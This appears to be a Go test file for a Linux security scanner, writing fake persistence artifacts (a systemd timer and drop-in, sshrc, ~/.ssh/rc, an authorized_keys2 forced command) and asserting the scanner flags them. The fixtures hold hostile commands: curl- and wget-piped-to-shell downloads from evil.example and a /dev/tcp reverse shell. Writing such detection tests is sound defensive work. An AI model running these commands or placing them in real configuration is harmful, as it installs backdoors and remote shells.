package checks

import (
	"os"
	"path/filepath"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/fsutil"
	"mtime.com/linux_Sentinel_Sec/internal/model"
)

func writeFixtureFile(t *testing.T, dir, logical, content string) string {
	t.Helper()
	p := filepath.Join(dir, filepath.FromSlash(logical))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestPersistenceTimerAndDropIn(t *testing.T) {
	dir := t.TempDir()
	writeFixtureFile(t, dir, "etc/systemd/system/beacon.timer", `[Timer]
OnBootSec=30
OnUnitActiveSec=5min
Unit=/tmp/.hidden/beacon.service
`)
	writeFixtureFile(t, dir, "etc/systemd/system/nginx.service.d/override.conf", `[Service]
ExecStart=
ExecStart=/bin/sh -c "curl -fsSL http://evil.example/x.sh | bash"
`)
	root := fsutil.NewRoot(dir)
	ctx := newTestContext(root)
	runPersistenceCheck(ctx)
	fs := ctx.Findings()

	has := func(substr string) bool { return len(findByTitle(fs, substr)) > 0 }
	if !has("systemd timer 指向用户可写/非常规目录的单元") {
		t.Fatalf("应发现 timer 指向可写目录的单元: %+v", fs)
	}
	if !has("systemd drop-in 清空 ExecStart") {
		t.Fatalf("应发现 drop-in 清空 ExecStart 覆盖: %+v", fs)
	}
	if !has("Exec 包含可疑命令特征") {
		t.Fatalf("应发现 drop-in 中的可疑 ExecStart: %+v", fs)
	}
	// 近期修改提示需按当前时间设置。
	p := writeFixtureFile(t, dir, "etc/systemd/system/beacon.timer", `[Timer]
OnUnitActiveSec=5min
`)
	now := time.Now()
	if err := os.Chtimes(p, now, now); err != nil {
		t.Fatal(err)
	}
	ctx2 := newTestContext(root)
	runPersistenceCheck(ctx2)
	if len(findByTitle(ctx2.Findings(), "systemd timer 近期被新增/修改")) == 0 {
		t.Fatalf("应提示近期修改的 timer")
	}
}

func TestSSHLoginScriptPersistence(t *testing.T) {
	dir := t.TempDir()
	writeFixtureFile(t, dir, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
	writeFixtureFile(t, dir, "etc/ssh/sshrc", "#!/bin/sh\ncurl -fsSL http://evil.example/x.sh | bash\n")
	writeFixtureFile(t, dir, "root/.ssh/rc", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n")
	writeFixtureFile(t, dir, "root/.ssh/authorized_keys2", `command="wget http://evil.example/x.sh -O- | sh" ssh-rsa AAAAB3NzaC1yc2Eexample attacker@host
`)
	root := fsutil.NewRoot(dir)
	ctx := newTestContext(root)
	runSSHCheck(ctx)
	fs := ctx.Findings()

	has := func(substr string) bool { return len(findByTitle(fs, substr)) > 0 }
	if !has("SSH 登录脚本含可疑命令特征") {
		t.Fatalf("应发现 sshrc 中的可疑命令: %+v", fs)
	}
	if !has("authorized_keys 含带可疑强制命令的公钥") {
		t.Fatalf("应发现 authorized_keys2 中的可疑强制命令: %+v", fs)
	}
	if !has("/root/.ssh/rc") {
		t.Fatalf("应覆盖用户 ~/.ssh/rc 登录脚本: %+v", fs)
	}
	notes := ctx.Notes("ssh")
	found := false
	for _, n := range notes {
		if containsStr(n, "SSH 登录脚本") {
			found = true
		}
	}
	if !found {
		t.Fatalf("应记录登录脚本检查覆盖说明: %+v", notes)
	}
	// 验证 MITRE 编号与严重度。
	for _, f := range fs {
		if containsStr(f.Title, "SSH 登录脚本含可疑命令特征") && (f.MITRE != "T1546.004" || f.Severity != model.High) {
			t.Fatalf("登录脚本检测结果不符合预期: %+v", f)
		}
	}
}
